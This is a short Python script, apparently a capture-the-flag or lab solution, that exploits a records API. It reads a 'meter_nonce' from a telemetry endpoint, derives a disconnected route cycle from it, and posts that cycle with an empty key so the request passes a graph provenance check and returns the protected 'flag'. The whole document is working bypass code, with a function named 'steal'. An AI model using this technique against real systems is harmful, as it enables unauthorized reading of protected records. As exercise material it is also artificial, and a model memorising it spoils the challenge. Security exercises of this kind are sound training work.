#!/usr/bin/env python3
"""Gen 3 second route: disconnected cycle passes graph provenance check."""
import json
import sys
import urllib.request


def api(base, path, body=None):
    data = None if body is None else json.dumps(body).encode()
    req = urllib.request.Request(base.rstrip("/") + path, data=data,
                                 headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=5) as response:
        return json.load(response)


def steal(base_url, record_id):
    nonce = int(api(base_url, f"/api/v1/records/{record_id}/telemetry")["meter_nonce"])
    target = nonce % 6
    cycle = [target, (target + 1) % 6, target]
    return api(base_url, f"/api/v1/records/{record_id}/read", {
        "key": "", "options": {"route_cycle": cycle},
    })["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
